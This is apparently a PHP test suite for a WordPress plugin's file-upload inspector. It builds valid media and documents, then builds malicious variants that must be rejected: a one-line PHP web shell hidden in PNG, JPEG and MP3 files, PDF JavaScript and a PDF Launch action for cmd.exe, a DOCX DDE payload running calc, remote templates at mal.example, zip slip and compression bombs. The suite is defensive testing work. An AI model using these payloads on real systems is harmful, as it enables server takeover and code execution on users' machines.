<?php
/**
 * Testes da inspeção de arquivos, sem WordPress:  php tests/arquivos.php
 * Monta na hora arquivos válidos e as técnicas comuns de quem tenta passar malware por mídia.
 * O antivírus aqui é falso (reconhece só a assinatura de teste EICAR); o real é testado em acesso-http.sh.
 */
declare(strict_types=1);

// Sem WordPress: as funções de tradução devolvem o texto como está (o domínio usa __() para os textos)
if (!function_exists('__')) {
    function __(string $t, string $d = 'default'): string { return $t; }
    function esc_html__(string $t, string $d = 'default'): string { return $t; }
}
spl_autoload_register(static function (string $c): void {
    $f = __DIR__ . '/../src/' . str_replace('\\', '/', substr($c, strlen('PortalSaberes\\'))) . '.php';
    if (str_starts_with($c, 'PortalSaberes\\') && is_file($f)) {
        require $f;
    }
});

use PortalSaberes\Domain\Arquivo\Antivirus;
use PortalSaberes\Domain\Arquivo\AntivirusIndisponivel;
use PortalSaberes\Domain\Arquivo\Formato;
use PortalSaberes\Domain\Arquivo\InspetorArquivo;

$falhas = 0;
$total = 0;
function confere(string $nome, mixed $obtido, mixed $esperado): void
{
    global $falhas, $total;
    $total++;
    if ($obtido !== $esperado) {
        $falhas++;
        echo "FALHOU  $nome: esperado ", var_export($esperado, true), ', veio ', var_export($obtido, true), "\n";
    }
}

final class AntivirusFalso implements Antivirus
{
    public bool $fora = false;
    public function examinar(string $caminho): string
    {
        if ($this->fora) {
            throw new AntivirusIndisponivel('fora');
        }
        return str_contains((string) file_get_contents($caminho), 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE') ? 'Eicar-Test-Signature' : '';
    }
}

$dir = sys_get_temp_dir() . '/ps-teste-arquivos-' . bin2hex(random_bytes(4));
mkdir($dir);
$av = new AntivirusFalso();
$insp = new InspetorArquivo($av);
/** Grava $bytes e inspeciona com o nome $nome. Retorna [aprovado, formato|null, motivo]. */
$testar = static function (string $nome, string $bytes) use ($dir, $insp): array {
    $c = $dir . '/' . bin2hex(random_bytes(6));
    file_put_contents($c, $bytes);
    $r = $insp->inspecionar($c, $nome, strlen($bytes));
    unlink($c);
    return [$r->aprovado, $r->formato?->value, $r->motivo];
};
$caixa = static fn(string $tipo, string $dados): string => pack('N', 8 + strlen($dados)) . $tipo . $dados;

// ---------- Arquivos válidos ----------
$img = imagecreatetruecolor(8, 8);
ob_start(); imagepng($img); $png = (string) ob_get_clean();
ob_start(); imagejpeg($img); $jpg = (string) ob_get_clean();
$webp = '';
if (function_exists('imagewebp')) { ob_start(); imagewebp($img); $webp = (string) ob_get_clean(); }
$mp4 = $caixa('ftyp', 'isom' . "\0\0\2\0" . 'isomiso2') . $caixa('moov', str_repeat("\0", 16)) . $caixa('mdat', random_bytes(256));
$m4a = $caixa('ftyp', 'M4A ' . "\0\0\0\0" . 'M4A isom') . $caixa('moov', '') . $caixa('mdat', random_bytes(64));
$fmt = 'fmt ' . pack('V', 16) . pack('vvVVvv', 1, 1, 8000, 8000, 1, 8);
$dadosWav = 'data' . pack('V', 100) . str_repeat("\x80", 100);
$wav = 'RIFF' . pack('V', 4 + strlen($fmt) + strlen($dadosWav)) . 'WAVE' . $fmt . $dadosWav;
$paginaOgg = static function (string $pacote, int $seq): string {
    $segs = str_split($pacote, 255);
    $tabela = implode('', array_map(static fn($s) => chr(strlen($s)), $segs));
    if (strlen($pacote) % 255 === 0) { $tabela .= "\0"; }
    return 'OggS' . "\0" . ($seq === 0 ? "\x02" : "\0") . str_repeat("\0", 8) . pack('V', 1) . pack('V', $seq) . pack('V', 0) . chr(strlen($tabela)) . $tabela . $pacote;
};
$ogg = $paginaOgg("\x01vorbis" . str_repeat("\0", 23), 0) . $paginaOgg(random_bytes(300), 1);
$mp3 = 'ID3' . "\x03\0\0" . "\0\0\0\x0A" . str_repeat("\0", 10) . "\xFF\xFB\x90\x64" . random_bytes(400);
$ebml = "\x1A\x45\xDF\xA3" . "\x8F" . "\x42\x82\x84webm" . str_repeat("\x42\x87\x81\x02", 2);
$corpoSeg = random_bytes(200);
$webm = $ebml . "\x18\x53\x80\x67" . "\x01\x00\x00\x00\x00\x00\x00" . chr(strlen($corpoSeg)) . $corpoSeg;
$pdf = "%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >> endobj\n"
    . "2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
    . "3 0 obj << /Type /Page /Parent 2 0 R /Annots [<< /A << /S /URI /URI (https://exemplo.org) >> >>] >> endobj\n"
    . "trailer << /Root 1 0 R >>\n%%EOF\n";

$validos = ['foto.png' => [$png, 'png'], 'Foto da Aldeia.JPG' => [$jpg, 'jpeg'], 'cantiga.mp4' => [$mp4, 'mp4'],
    'fala.m4a' => [$m4a, 'm4a'], 'som.wav' => [$wav, 'wav'], 'canto.ogg' => [$ogg, 'ogg'], 'conversa.mp3' => [$mp3, 'mp3'],
    'video.webm' => [$webm, 'webm'], 'livro.pdf' => [$pdf, 'pdf']];
if ($webp !== '') { $validos['foto.webp'] = [$webp, 'webp']; }
foreach ($validos as $nome => [$bytes, $formato]) {
    [$ok, $f, $motivo] = $testar($nome, $bytes);
    confere("válido $nome", [$ok, $f, $motivo], [true, $formato, '']);
}

// ---------- Ataques: cada um precisa ser recusado ----------
$recusa = static function (string $nome, string $bytes, string $trecho) use ($testar): void {
    [$ok, , $motivo] = $testar($nome, $bytes);
    confere("recusa $nome ($trecho)", $ok, false);
    if ($trecho !== '' && !str_contains($motivo, $trecho)) {
        confere("motivo $nome", $motivo, "…{$trecho}…");
    }
};
$php = '<?php system($_GET["c"]); ?>';
$recusa('shell.php', $php, 'extensão de programa');
$recusa('foto.php.jpg', $jpg, 'extensão de programa');
$recusa('foto.jpg', "MZ\x90\0" . random_bytes(200), 'não é aceito');                 // executável Windows renomeado
$recusa('foto.jpg', "\x7FELF" . random_bytes(200), 'não é aceito');                  // executável Linux renomeado
$recusa('foto.jpg', "<svg onload=alert(1)>", 'não é aceito');                       // SVG com script
$recusa('foto.jpg', "PK\x03\x04" . random_bytes(100), 'não é aceito');               // ZIP/Office/JAR
$recusa('foto.jpg', $png, 'conteúdo é imagem (.png)');                              // extensão trocada
$recusa('foto.png', $png . $php, 'depois do fim');                                  // PHP colado no fim do PNG
$tEXt = 'tEXt' . "Comment\0" . $php;
$pngComPhp = substr($png, 0, 33) . pack('N', strlen($tEXt) - 4) . $tEXt . pack('N', crc32($tEXt)) . substr($png, 33);
$recusa('foto.png', $pngComPhp, 'código de programa');                              // PHP dentro de um bloco válido
$recusa('foto.jpg', $jpg . $php, 'código de programa');                             // PHP no fim do JPEG
$recusa('foto.jpg', $jpg . '<script>fetch("//x")</script>', 'código de programa');  // script no JPEG
$recusa('foto.png', substr($png, 0, -6) . 'XXXXXX', 'corrompido');                  // CRC/estrutura quebrada
$zip = "PK\x03\x04" . str_repeat('A', 30) . "PK\x05\x06" . str_repeat("\0", 18);
$recusa('cantiga.mp4', $mp4 . $zip, 'depois do fim');                               // ZIP colado no vídeo
$recusa('cantiga.mp4', $caixa('ftyp', 'isom' . "\0\0\0\0") . $caixa('moov', '') . $caixa('mdat', $zip), 'ZIP');  // ZIP dentro do vídeo
$recusa('video.mov', $caixa('ftyp', 'qt  ' . "\0\0\0\0") . $caixa('moov', ''), 'não é aceito'); // QuickTime fora
$recusa('cantiga.mp4', $caixa('ftyp', 'isom' . "\0\0\0\0") . $caixa('mdat', 'x'), 'corrompido'); // sem moov
$recusa('som.wav', $wav . $php, 'depois do fim');
$recusa('canto.ogg', $ogg . 'lixo', 'depois do fim');
$recusa('video.webm', $webm . $php, 'depois do fim');
$recusa('conversa.mp3', $mp3 . "\n" . $php . "\n", 'código de programa');
$recusa('livro.pdf', str_replace('/OpenAction [3 0 R /Fit]', '/OpenAction << /S /JavaScript /JS (app.alert(1)) >>', $pdf), 'JavaScript');
$recusa('livro.pdf', str_replace('/Type /Catalog', '/Type /Catalog /Names << /J#61vaScript 4 0 R >>', $pdf), 'JavaScript'); // nome com escape
$recusa('livro.pdf', str_replace('/Type /Catalog', '/Type /Catalog /OpenAction << /S /Launch /F (cmd.exe) >>', $pdf), 'Launch');
$recusa('livro.pdf', str_replace('/Type /Catalog', '/Type /Catalog /Names << /EmbeddedFiles 5 0 R >>', $pdf), 'EmbeddedFile');
$recusa('livro.pdf', str_replace('trailer <<', 'trailer << /Encrypt 9 0 R', $pdf), 'criptografado');
$oculto = gzcompress('4 0 obj << /S /JavaScript /JS (this.exportDataObject()) >> endobj');
$pdfObjStm = str_replace("trailer", "6 0 obj << /Type /ObjStm /Filter /FlateDecode /Length " . strlen($oculto) . " >>\nstream\n$oculto\nendstream\nendobj\ntrailer", $pdf);
$recusa('livro.pdf', $pdfObjStm, 'JavaScript');                                     // JS escondido em fluxo comprimido
$bomba = gzcompress(str_repeat("\0", 30 * 1024 * 1024), 9);
$recusa('livro.pdf', str_replace("trailer", "7 0 obj << /Filter /FlateDecode /Length " . strlen($bomba) . " >>\nstream\n$bomba\nendstream\nendobj\ntrailer", $pdf), 'bomba');
$recusa('livro.pdf', "%PDF-1.4\n1 0 obj << >> endobj\n", 'incompleto');               // sem %%EOF
$eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
$recusa('livro.pdf', str_replace('%%EOF', "% $eicar\n%%EOF", $pdf), 'antivírus');
$av->fora = true;
$recusa('livro.pdf', $pdf, 'fora do ar');                                           // antivírus fora: recusa
$av->fora = false;

// ---------- Documentos de texto (DOCX, ODT, DOC) ----------
/** Monta um ZIP com as partes dadas (nome => conteúdo). $senha cifra a primeira parte. */
$zip = static function (array $partes, string $senha = '') use ($dir): string {
    $c = "$dir/z" . bin2hex(random_bytes(4)) . '.zip';
    $z = new ZipArchive();
    $z->open($c, ZipArchive::CREATE);
    foreach ($partes as $nome => $conteudo) {
        $z->addFromString($nome, $conteudo);
        if ($senha !== '') { $z->setEncryptionName($nome, ZipArchive::EM_AES_256, $senha); $senha = ''; }
    }
    $z->close();
    $bytes = (string) file_get_contents($c);
    unlink($c);
    return $bytes;
};
$tiposDocx = '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/>'
    . '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';
$relsDocx = '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>';
$corpoDocx = static fn(string $p = '<w:p><w:r><w:t>Saber da aldeia</w:t></w:r></w:p>'): string
    => '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' . $p . '</w:body></w:document>';
$docx = static fn(array $extra = [], ?string $tipos = null, ?string $corpo = null) => $zip(['[Content_Types].xml' => $tipos ?? $tiposDocx, '_rels/.rels' => $relsDocx,
    'word/document.xml' => $corpo ?? $corpoDocx()] + $extra);
$relDoc = static fn(string $tipo, string $alvo) => '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
    . '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/' . $tipo . '" Target="' . $alvo . '" TargetMode="External"/></Relationships>';
$odt = static fn(array $extra = [], string $conteudo = '<office:document-content><office:body><office:text><text:p>Saber</text:p></office:text></office:body></office:document-content>')
    => $zip(['mimetype' => 'application/vnd.oasis.opendocument.text', 'content.xml' => $conteudo, 'META-INF/manifest.xml' => '<manifest:manifest/>'] + $extra);
$u16 = static fn(string $t): string => mb_convert_encoding($t, 'UTF-16LE', 'UTF-8');
// DOC de verdade (arquivo composto OLE, setores de 512): cabeçalho, 1 setor de FAT, diretório e um setor de conteúdo.
// $texto entra no conteúdo (não no diretório), para provar que palavras do texto não contam como partes.
$ole = static function (array $fluxos, string $texto = '') use ($u16): string {
    $porSetor = 4;
    $nDir = max(1, (int) ceil(count($fluxos) / $porSetor));
    $fim = 0xFFFFFFFE;
    $cab = "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" . str_repeat("\0", 16) . pack('vvvvv', 0x3E, 3, 0xFFFE, 9, 6) . str_repeat("\0", 10)
        . pack('VVVVVVVVV', 1, 1, 0, 4096, $fim, 0, $fim, 0, 0);
    $cab = substr($cab . pack('V', 0) . str_repeat("\xFF", 108 * 4), 0, 512);
    $fat = [0xFFFFFFFD];
    for ($i = 1; $i <= $nDir; $i++) {
        $fat[] = $i < $nDir ? $i + 1 : $fim;
    }
    $fat[] = $fim; // setor de conteúdo
    $fat = substr(pack('V*', ...$fat) . str_repeat("\xFF", 512), 0, 512);
    $dir = '';
    foreach ($fluxos as $i => $nome) {
        $n = $u16($nome) . "\0\0";
        $dir .= str_pad($n, 64, "\0") . pack('vCC', strlen($n), $i === 0 ? 5 : 2, 1) . str_repeat("\0", 60);
    }
    $dir = str_pad($dir, $nDir * 512, "\0");
    return $cab . $fat . $dir . str_pad($u16($texto), 512, "\0");
};

foreach (['relatorio.docx' => [$docx(), 'docx'], 'Livro da Escola.DOCX' => [$docx(['word/_rels/document.xml.rels' => $relDoc('hyperlink', 'https://exemplo.org')]), 'docx'],
    'texto.odt' => [$odt(), 'odt'], 'antigo.doc' => [$ole(['Root Entry', 'WordDocument', '1Table']), 'doc']] as $nome => [$bytes, $formato]) {
    confere("válido $nome", $testar($nome, $bytes), [true, $formato, '']);  // link externo comum (hyperlink) pode
}
// Arquivos reais, gerados pelo LibreOffice (tests/fixtures)
foreach (['doc', 'docx', 'odt'] as $ext) {
    confere("válido real .$ext", $testar("real.$ext", (string) file_get_contents(__DIR__ . "/fixtures/documento.$ext")), [true, $ext, '']);
}
$recusa('relatorio.docx', $docx(['word/vbaProject.bin' => random_bytes(64)]), 'macro');                          // DOCM renomeado
$recusa('relatorio.docx', $docx([], str_replace('document.main+xml', 'document.macroEnabled.main+xml', $tiposDocx)), 'macro');
$recusa('relatorio.docx', $docx(['word/activeX/activeX1.xml' => '<ax/>']), 'macro');                             // controle ActiveX
$recusa('relatorio.docx', $docx(['word/embeddings/oleObject1.bin' => random_bytes(64)]), 'objeto');              // objeto OLE embutido
$recusa('relatorio.docx', $docx(['word/_rels/settings.xml.rels' => $relDoc('attachedTemplate', 'http://mal.example/m.dotm')]), 'internet'); // modelo remoto
$recusa('relatorio.docx', $docx(['word/_rels/document.xml.rels' => $relDoc('oleObject', 'http://mal.example/x')]), 'internet');
$recusa('relatorio.docx', $docx([], null, $corpoDocx('<w:p><w:r><w:instrText> DDEAUTO c:\\\\windows\\\\cmd.exe "/c calc"</w:instrText></w:r></w:p>')), 'DDE');
$recusa('relatorio.docx', $zip(['[Content_Types].xml' => $tiposDocx, 'word/document.xml' => $corpoDocx()], 'segredo'), 'senha');
$recusa('relatorio.docx', $docx(['../../fora.txt' => 'x']), 'defeito');                                           // sai da pasta (zip slip)
$recusa('relatorio.docx', $docx(['word/media/bomba.xml' => str_repeat("\0", 40 * 1024 * 1024)]), 'grande demais');       // bomba de compressão
$recusa('relatorio.docx', substr($docx(), 0, 200), '');                                                           // pacote cortado
$recusa('pacote.docx', $zip(['leiame.txt' => 'não é documento']), 'não é aceito');                               // ZIP comum com nome de DOCX
$recusa('relatorio.pdf', $docx(), 'o conteúdo é documento de texto');                                            // extensão trocada
$recusa('texto.odt', $odt(['Basic/Standard/Module1.xml' => '<script:module/>']), 'macro');
$recusa('texto.odt', $odt([], '<office:document-content><office:event-listeners><script:event-listener script:event-name="dom:load"/></office:event-listeners></office:document-content>'), 'roda sozinho');
$recusa('texto.odt', $odt(['Object 1/content.xml' => '<x/>']), 'objeto');
$recusa('antigo.doc', $ole(['Root Entry', 'WordDocument', 'Macros', 'VBA', '_VBA_PROJECT']), 'macro');
$recusa('antigo.doc', $ole(['Root Entry', 'WordDocument', 'ObjectPool']), 'objeto');
$recusa('antigo.doc', $ole(['Root Entry', 'Workbook']), 'não é um documento do Word');                          // planilha com nome de DOC
$recusa('antigo.doc', $ole(['Root Entry', 'WordDocument']) . "<?php system(\$_GET['c']); ?>", 'código');          // PHP colado no fim
confere('válido: texto do DOC com a palavra Macros não é macro', $testar('planilhas.doc', $ole(['Root Entry', 'WordDocument', '1Table'], 'Como gravar Macros e usar ObjectPool')), [true, 'doc', '']);
$recusa('antigo.doc', $ole(['Root Entry', 'WordDocument', '1Table', 'Data', 'SummaryInformation', '_VBA_PROJECT_CUR']), 'macro'); // diretório em 2 setores
$recusa('antigo.doc', "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" . random_bytes(1024), '');                                   // cabeçalho OLE e lixo
// DOCX: documento importado (altChunk), RTF no pacote e DDE picado em pedaços
$recusa('relatorio.docx', $docx(['word/afchunk.rtf' => '{\\rtf1 {\\object}}']), 'objetos');
$recusa('relatorio.docx', $docx(['word/_rels/document.xml.rels' => '<Relationships><Relationship Id="rId8" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="parte.xml"/></Relationships>']), 'objetos');
$recusa('relatorio.docx', $docx([], null, $corpoDocx('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:r><w:instrText>EAUTO c:\\cmd.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')), 'DDE');
$recusa('relatorio.docx', $docx([], null, $corpoDocx('<w:p><w:fldSimple w:instr=" INCLUDETEXT &quot;http://mal.example/x&quot;"/></w:p>')), 'DDE');
confere('válido: campo comum (página) passa', $testar('relatorio.docx', $docx([], null, $corpoDocx('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'))), [true, 'docx', '']);
confere('detecta zip sem conteúdo como nada', Formato::detectar("PK\x03\x04" . str_repeat("\0", 26)), null);

// Tamanho anunciado diferente do recebido (envio truncado ou forjado)
$c = "$dir/t"; file_put_contents($c, $png);
confere('tamanho diferente', $insp->inspecionar($c, 'foto.png', strlen($png) + 1)->aprovado, false);
unlink($c);

// Assinaturas
confere('detecta heic como nada', Formato::detectar("\0\0\0\x18ftypheic"), null);
confere('detecta ogg de vídeo como nada', Formato::detectar("OggS\0\x02" . str_repeat("\0", 22) . "\x80theora"), null);

rmdir($dir);
echo $falhas === 0 ? "$total testes passaram\n" : "$falhas de $total falharam\n";
exit($falhas === 0 ? 0 : 1);
